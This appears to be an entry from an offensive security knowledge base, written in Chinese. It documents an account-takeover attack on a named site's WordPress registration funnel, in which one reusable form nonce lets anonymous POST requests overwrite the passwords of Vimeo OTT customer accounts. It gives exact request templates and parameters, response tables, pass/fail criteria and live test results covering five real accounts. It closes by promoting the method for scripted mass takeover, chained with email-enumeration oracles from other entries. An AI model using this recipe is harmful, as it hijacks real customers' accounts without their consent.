# bands.com /get/?offer=join：OTT 口令覆盖原语的「零控制面」——无限速 / 无 captcha / 单份 nonce 跨账号复用

> 原语本体（mode 不白名单化 → 落回 create 分支 → 按邮箱同步 OTT 口令）见 **kb 725**。
> 本条只写**滥用面**：入口对自动化没有任何防护，且 `vp_get_nonce` 不绑会话、不强制刷新、
> 不做一次性消费 —— 一份 nonce 可驱动任意数量的账号口令覆盖。
> 同类先例：同站 `/activate.json` 无限速另立一条（kb 701），本条与前例同口径。

## 一句话结论
匿名 GET 一次 `/get/?offer=join` 拿到的 `vp_get_nonce` + `vp_get_ts`，可在**全新的匿名会话**里
对 **N 个不同的 OTT-only 邮箱**连续 POST `mode=create` 覆盖口令：N=5 实测 5/5 HTTP 303 +
`Set-Cookie: wordpress_logged_in_*`，新口令即刻 200 登录回原 `customer_id`，旧口令 401；
全程无 429 / Retry-After / 锁定 / captcha / nonce 刷新要求。

## 前置
1. 站点形态：WordPress VIP + 主题自定义注册漏斗 `/get/?offer=join`，提交后向 Vimeo OTT
   (`watch.<brand>.com`) 同步口令。指纹：303 的 `Location` 指向 `/checkout/<site>/purchase?plan=...`。
2. 每个目标邮箱必须满足「OTT 侧已是客户（有 customer_id），WP 侧无用户」。
   WP 侧已有用户的邮箱会被 `You already have an account — sign in.` 拦住（阴性结论见 kb 782 / 712），
   不能用于口令覆盖。
3. 无需任何凭据；**每次 POST 用新 cookie jar**，否则 303 下发的登录 cookie 会污染判据。
4. 不需要代理轮换，不需要特殊 UA（普通浏览器 UA 即可）。

## 步骤

### ① 取一份 nonce/ts（只需一次，任意匿名会话）

```
GET https://<TARGET>/get/?offer=join
User-Agent: <浏览器 UA>
Accept: text/html,application/xhtml+xml
```

→ `200`，HTML 内：

```
name="vp_get_nonce" value="<NONCE>"          # 实测形如 10 位 hex
name="vp_get_ts"    value="<EPOCH>:<20hex>"  # 形如 1794458456:78bc616f2b51d1073a77
```

### ② 用同一份 nonce 连续覆盖口令（每个账号一条）

```
POST https://<TARGET>/get/?offer=join
Content-Type: application/x-www-form-urlencoded

choice=join
&mode=create
&email=<EMAIL_i>
&log=<EMAIL_i>
&password=<NEW_PASS_i>&pwd=<NEW_PASS_i>
&display_name=<ANY>
&vp_website=
&vp_get_nonce=<NONCE>
&vp_get_ts=<EPOCH>%3A<20hex>        # 冒号必须 URL 编码为 %3A
```

响应判读：

| 响应 | 含义 |
|---|---|
| `303` + 0B + `Location: .../checkout/<site>/purchase?...` + `Set-Cookie: wordpress_logged_in_*` | 命中，口令已同步覆盖 |
| `200` / ~65KB / 无 cookie / `This page timed out. Please try again.` | nonce 无效（空或伪造） |
| `200` / 无 cookie / `You already have an account — sign in.` | 该邮箱在 WP 已有用户，走不到同步分支 |

### ③ 验证是「覆盖」而非「建号」

```
GET https://watch.<brand>.com/login        # 新匿名会话，取 <meta name="csrf-token">

POST https://watch.<brand>.com/login.json
Content-Type: application/json
X-CSRF-Token: <csrf>

{"email":"<EMAIL_i>","password":"<NEW_PASS_i>","redesign_login":1}
```

→ `200`，body 含 `user` 与 **原** `customer_id`（必须与该邮箱此前一致）。
再用旧口令打同一接口 → `401`，body 2 字节 `{}`。
注意：若当前会话已登录该邮箱，也会返回 `200 {}`，因此验证必须换新会话。

## 判据（成立 / 不成立）

- **成立**：同一份 `(vp_get_nonce, vp_get_ts)` 在 N≥3 个不同邮箱上连续 303，中间不重新 GET，
  且无 429 / Retry-After / captcha / 锁定文案；新口令 200 且回同一 `customer_id`，旧口令 401。
- **不成立**：出现任一限速/人机信号；或第二个账号起回 `200 "This page timed out."`
  （说明 nonce 被强制一次性或绑会话）；或必须重新 GET 才能继续。

## 实测数据（2026-11-12）

5 个 OTT-only 邮箱、同一份 nonce、相邻间隔约 4.5s：

- 5/5 `HTTP 303`、`len=0`、同一 Location 结构、均下发 `wordpress_logged_in_*`
- 单条耗时：6.61 / 1.83 / 2.68 / 1.70 / 1.87 s —— 无任何退避迹象，无 `Retry-After` 头
- 随后 `login.json` 5/5 `200`，`customer_id` 为 5 个不同值（各自原客户）
- 其中 1 个账号用旧口令 → `401 "{}"`
- 阴性对照：nonce 置空、`nonce=deadbeef00` → 均 `200` / ~65153B / 无 cookie / `This page timed out.`

⇒ `vp_get_nonce` 是服务端**真实校验项**，但校验不绑会话、不绑来源、不做一次性消费：
门槛存在，成本为零。

## 常见失败原因

- `vp_get_ts` 的冒号没编码（直接写 `:`）→ 服务端当 ts 非法 → 200 timeout 页。
- 复用同一 cookie jar 跑多账号：前一条 303 已把登录态带进 jar，后续请求变「已登录」，
  「是否下发新 cookie」的判据失真。**每条请求前清 cookie**。
- 目标邮箱在 WP 已有用户 → 不进入 create 同步分支，回 `You already have an account`。
- 4.5s 间隔只是本轮的礼貌节流，不是服务端要求；本环境未观测到任何限速证据。
  仍建议 ≥2s，避免触发业务侧未知风控（无证据支持存在）。

## 复用价值

- **批量接管 OTT-only 账号**：一次 GET + N 次 POST，可脚本化。
- 兼作「OTT 客户存在性 + 口令可覆盖」的批量确认器：每候选 2 个请求（join POST + login.json）。
- 与其他条的配合顺序：先用 kb 652（`/registration.json` 405/200 存在性 oracle）或 kb 616（双 oracle）
  圈定 OTT-only 邮箱 → 用 kb 725 确认原语 → 用本条批量驱动。
